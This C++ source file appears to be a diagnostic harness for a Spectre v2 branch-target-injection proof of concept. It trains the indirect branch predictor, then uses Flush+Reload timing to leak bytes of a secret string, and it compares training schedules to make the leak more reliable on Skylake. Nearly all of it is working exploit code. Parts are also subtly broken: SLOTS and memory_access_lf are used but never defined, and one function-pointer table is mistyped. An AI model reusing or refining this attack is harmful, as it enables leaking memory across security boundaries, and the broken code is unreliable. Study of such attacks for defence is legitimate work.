/* Diagnostic for spectrev2 (branch target injection) stability.
 *
 * Measures per-byte: trials-to-first-hit distribution and hit correctness
 * (leaked secret vs noise), as a function of the train:attack ratio.
 * Upstream is 5 train calls then 1 attack call per trial (train_n=6); classic
 * v2 PoCs train much more per attack. Everything else matches main.cpp
 * byte-for-byte (same 01.asm gadgets, same scan order, same <100 cutoff).
 *
 * usage: taskset -c N ./diag_v2 [train_n] [resolutions] [trial_cap]
 *   train_n      default 6 (upstream: 5 train + 1 attack)
 *   resolutions  default 15 leak attempts measured per byte
 *   trial_cap    default 600 trials per leak attempt
 */
#include <stdio.h>
#include <stdlib.h>
#include <x86intrin.h>
#include <cstdint>
#include <string.h>

extern "C" {
uint64_t memory_access(void *target);
uint64_t indirect_call(const void *proc,
                       const void *target_memory,
                       const void *probe_start);
void touch_and_break(uint8_t *target_memory, uint8_t *probe_start);
}

const char TheAnswer[] = "Answer to the Ultimate Question of Life, The Universe, and Everything is 42";
#define probe_lines 256
uint64_t tat[probe_lines];
uint8_t probe[probe_lines * 4096];
uint8_t fake_probe[probe_lines * 4096];
uint8_t *array = NULL;

void do_nothing(uint8_t *, uint8_t *) {}

static int one_attempt(const void *target_address, unsigned train_n,
                       unsigned cap, int *trials_used)
{
	uint8_t train_and_attack[64];
	memset(train_and_attack, 0, sizeof(train_and_attack));
	train_and_attack[train_n - 1] = 1;	/* last slot is the attack */
	void (*target_proc)(uint8_t *, uint8_t *) = nullptr;
	void *call_destination = reinterpret_cast<void *>(&target_proc);

	for (unsigned trial = 0; trial < cap; ++trial) {
		for (int i = 0; i < probe_lines; i++)
			_mm_clflush(&probe[i * 4096]);
		for (unsigned x = 0; x < train_n; ++x) {
			target_proc = (x == train_n - 1) ? do_nothing : touch_and_break;
			array = (x == train_n - 1) ? probe : fake_probe;
			indirect_call(call_destination, target_address, array);
		}
		for (int i = 0; i < probe_lines; i++) {
			int mix_i = ((i * 167) + 13) & 255;
			tat[mix_i] = memory_access(&probe[mix_i * 4096]);
		}
		int idx_min = 1;
		for (int i = 1; i < probe_lines; ++i)
			if (tat[i] < tat[idx_min]) idx_min = i;
		if (tat[idx_min] < 100) {
			*trials_used = (int)trial + 1;
			return idx_min;
		}
	}
	*trials_used = (int)cap;
	return -1;
}

/* mode 1: branch-free slot selection + train,train,attack pass cycle.
 * Skylake's indirect predictor is (IP, branch-history) keyed: in the
 * upstream shape the attack slot's ternary takes a different branch than
 * the training slots, so the attack call queries an unpoisoned entry and
 * almost never mispredicts. Here every slot executes an identical
 * instruction path (pure table loads, no data-dependent branches), and
 * the attack pass is always preceded by a training pass with the same
 * history shape, so its entry is freshly poisoned. */
static const void (*PROCS[2])(uint8_t *, uint8_t *) = {touch_and_break, do_nothing};
static uint8_t *const ARRS[2] = {fake_probe, probe};

/* mode 2: t0 training passes, then k attack passes with `refresh` training
 * passes between consecutive attacks, one flush+scan per trial. Tests
 * whether consecutive attacks fire independently and how much retraining
 * the entry needs between attacks. */
static int one_attempt_multi(const void *target_address,
                              unsigned cap, unsigned t0, unsigned refresh,
                              unsigned k, int *trials_used)
{
	void (*target_proc)(uint8_t *, uint8_t *) = nullptr;
	void *call_destination = reinterpret_cast<void *>(&target_proc);
	static uint8_t sched[128 * SLOTS];
	unsigned passes = 0;
	memset(sched, 0, sizeof(sched));
	for (unsigned p = 0; p < t0 && passes < 128; ++p, ++passes)
		;
	for (unsigned g = 0; g < k; ++g) {
		sched[passes * SLOTS + (SLOTS - 1)] = 1;
		++passes;
		if (g + 1 < k)
			for (unsigned p = 0; p < refresh && passes < 128; ++p, ++passes)
				;
	}

	for (unsigned trial = 0; trial < cap; ++trial) {
		for (int i = 0; i < probe_lines; i++)
			_mm_clflush(&probe[i * 4096]);
		for (unsigned pass = 0; pass < passes; ++pass) {
			for (int x = 0; x < SLOTS; ++x) {
				int a = sched[pass * SLOTS + x];
				target_proc = (void (*)(uint8_t *, uint8_t *))(uintptr_t)PROCS[a];
				array = ARRS[a];
				indirect_call(call_destination, target_address, array);
			}
		}
		for (int i = 0; i < probe_lines; i++) {
			int mix_i = ((i * 167) + 13) & 255;
			tat[mix_i] = memory_access_lf(&probe[mix_i * 4096]);
		}
		int idx_min = 1;
		for (int i = 1; i < probe_lines; ++i)
			if (tat[i] < tat[idx_min]) idx_min = i;
		if (tat[idx_min] < 100) {
			*trials_used = (int)trial + 1;
			return idx_min;
		}
	}
	*trials_used = (int)cap;
	return -1;
}

static int one_attempt_sched(const void *target_address,
                             unsigned cap, unsigned t_count, int *trials_used)
{
	void (*target_proc)(uint8_t *, uint8_t *) = nullptr;
	void *call_destination = reinterpret_cast<void *>(&target_proc);
	/* t_count training passes then one attack pass; every slot is a
	 * table load so the instruction path is identical for all slots. */
	uint8_t sched[64][6];
	memset(sched, 0, sizeof(sched));
	sched[t_count][5] = 1;

	for (unsigned trial = 0; trial < cap; ++trial) {
		for (int i = 0; i < probe_lines; i++)
			_mm_clflush(&probe[i * 4096]);
		for (unsigned pass = 0; pass <= t_count; ++pass) {
			for (int x = 0; x < 6; ++x) {
				int a = sched[pass][x];
				target_proc = (void (*)(uint8_t *, uint8_t *))(uintptr_t)PROCS[a];
				array = ARRS[a];
				indirect_call(call_destination, target_address, array);
			}
		}
		for (int i = 0; i < probe_lines; i++) {
			int mix_i = ((i * 167) + 13) & 255;
			tat[mix_i] = memory_access(&probe[mix_i * 4096]);
		}
		int idx_min = 1;
		for (int i = 1; i < probe_lines; ++i)
			if (tat[i] < tat[idx_min]) idx_min = i;
		if (tat[idx_min] < 100) {
			*trials_used = (int)trial + 1;
			return idx_min;
		}
	}
	*trials_used = (int)cap;
	return -1;
}

int main(int argc, char **argv)
{
	unsigned train_n = argc > 1 ? (unsigned)atoi(argv[1]) : 6;
	unsigned resolutions = argc > 2 ? (unsigned)atoi(argv[2]) : 15;
	unsigned cap = argc > 3 ? (unsigned)atoi(argv[3]) : 600;
	int mode = argc > 4 ? atoi(argv[4]) : 0;	/* 0 upstream, 1 TTA, 2 multi */
	unsigned t_count = argc > 5 ? (unsigned)atoi(argv[5]) : 2;
	unsigned t0 = t_count;			/* mode 2: initial train passes */
	unsigned refresh = argc > 6 ? (unsigned)atoi(argv[6]) : 8;
	unsigned k = argc > 7 ? (unsigned)atoi(argv[7]) : 4;
	for (int i = 0; i < (int)sizeof(probe); i++)
		probe[i] = i;

	for (int offset = 0; offset < 4; ++offset) {
		unsigned hits = 0, noise = 0, capped = 0, correct = 0;
		unsigned long tr_sum = 0, tr_min = ~0ul, tr_max = 0;
		for (unsigned r = 0; r < resolutions; ++r) {
			int tu;
			int v;
			if (mode == 2)
				v = one_attempt_multi(TheAnswer + offset, cap, t0, refresh, k, &tu);
			else if (mode == 1)
				v = one_attempt_sched(TheAnswer + offset, cap, t_count, &tu);
			else
				v = one_attempt(TheAnswer + offset, train_n, cap, &tu);
			if (v < 0) {
				capped++;
				continue;
			}
			hits++;
			tr_sum += (unsigned long)tu;
			if ((unsigned long)tu < tr_min) tr_min = (unsigned long)tu;
			if ((unsigned long)tu > tr_max) tr_max = (unsigned long)tu;
			if (v == (unsigned char)TheAnswer[offset]) correct++;
			else noise++;
		}
		printf("offset %d secret '%c': mode=%d res=%u hits=%u correct=%u "
		       "noise=%u capped=%u avg_trials=%lu min=%lu max=%lu\n",
		       offset, TheAnswer[offset], mode, resolutions, hits,
		       correct, noise, capped, hits ? tr_sum / hits : 0,
		       tr_min == ~0ul ? 0 : tr_min, tr_max);
	}
	return 0;
}
